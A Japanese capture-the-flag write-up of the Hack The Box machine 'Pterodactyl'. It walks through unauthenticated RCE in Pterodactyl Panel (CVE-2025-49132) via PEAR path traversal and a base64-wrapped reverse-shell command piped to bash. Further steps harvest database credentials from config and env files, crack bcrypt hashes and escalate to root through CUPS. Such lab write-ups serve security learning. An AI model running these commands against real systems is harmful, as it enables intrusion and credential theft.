# Pterodactyl

| | |
|---|---|
| OS | Linux |
| Difficulty | Hard |
| 攻略日 | 2026-07 |
| 主要テクニック | Pterodactyl Panel 未認証RCE (CVE-2025-49132) / 設定・環境変数からの認証情報取得 / bcryptクラック / CUPS (631) 経由の権限昇格 |

## Recon

`pterodactyl.htb` は MonitorLand という Minecraft コミュニティサイト。`play.pterodactyl.htb` も同ページにリダイレクトされる。

![](../img/Pterodactyl_01.png)

`/changelog.txt` に構成とバージョンが列挙されている。

- Pterodactyl Panel v1.11.10
- phpinfo() による一時的なデバッグ有効 / PHP-PEAR 有効 / PHP-FPM
- MariaDB 11.8.3, PHP 8.4.8, nginx 1.21.5

Pterodactyl Panel は v1.11.11 で **CVE-2025-49132**（未認証RCE）が修正されている。v1.11.10 は対象。

サブドメインを ffuf で探すとパネルが見つかる。

```
ffuf -w subdomains-top1million-20000.txt -u http://pterodactyl.htb/ -H "Host: FUZZ.pterodactyl.htb" -fs 145
# => panel.pterodactyl.htb
```

## Foothold

### CVE-2025-49132 (Pterodactyl Panel 未認証RCE)

この脆弱性は、パストラバーサルで PEAR の `pearcmd` を呼び出し、任意PHPを `/tmp/payload.php` として保存→実行させるもの。PoC の PEAR パスはデフォルトで `/usr/local/lib/php` を指すが、`phpinfo.php` の `include_path` を見ると実体は `/usr/share/php/PEAR` なので、そこに書き換える。

```
python3 poc.py panel.pterodactyl.htb '<command>'
```

コマンド実行自体は成功する（レスポンスに `id` の結果が返る）が、特殊文字がペイロードを壊す。そこで**コマンドをbase64エンコードして送信**する。

```
python3 poc.py panel.pterodactyl.htb 'echo "<base64 reverse shell>" | base64 -d | bash'
```

nc で待ち受けると `wwwrun` (uid=474) のシェルを取得。

> 補足: phpinfo が公開されていると `include_path` 等の内部パスが分かり、PEAR系PoCのパス調整に直結する。デバッグ機能の本番放置が攻撃を成立させている。

### 設定・環境変数 → user

`/var/www/pterodactyl/config/database.php` と `env` から重要情報を取得。

- `DB_USERNAME=pterodactyl` / `DB_PASSWORD=<REDACTED>`
- `APP_KEY=<REDACTED>` / `HASHIDS_SALT=<REDACTED>`

user.txt を取得。DB `panel` の users テーブルには headmonitor / phileasfogg3 の bcrypt ハッシュがある。

### bcrypt クラック → phileasfogg3

phileasfogg3 のハッシュを hashcat でクラックし、SSH ログイン。

```
$ ssh phileasfogg3@10.129.1.141
$ id
uid=1002(phileasfogg3) gid=100(users) groups=100(users)
```

## Privilege Escalation

ローカルの 631 番で **CUPS 2.2.7** が動作している。SSH ポートフォワードで手元から確認する。

```
ssh -L 631:127.0.0.1:631 phileasfogg3@10.129.1.141
```

![](../img/Pterodactyl_28.png)

pspy で、root がパネルの cron（`artisan schedule:run`）を定期実行しているのも確認できる。

![](../img/Pterodactyl_30.png)

CUPS 2.2.7 の既知の脆弱性（IPP 経由の RCE 系）を突き、SUID シェルを用意して root を取得する。

> 補足: 内部ポート (127.0.0.1:631) はポートフォワードで初めて触れる。外から見えないサービスこそ権限昇格の本命になりやすい。

## Lessons Learned

- `changelog.txt` のような構成ファイルはバージョンの宝庫。製品＋バージョンが割れたら最新の既知CVE（ここでは CVE-2025-49132）へ直結する。
- phpinfo の公開は `include_path` など内部パスを漏らし、PEAR系RCEのパス調整を可能にする。
- PoCで特殊文字が通らない時は、ペイロードを base64 で包んで `base64 -d | bash` に落とす。
- 設定ファイルと環境変数 (`env`) はアプリの認証情報の一次情報源。
- 内部ポートのサービス（CUPS 631等）はポートフォワードで到達し、権限昇格の起点にする。
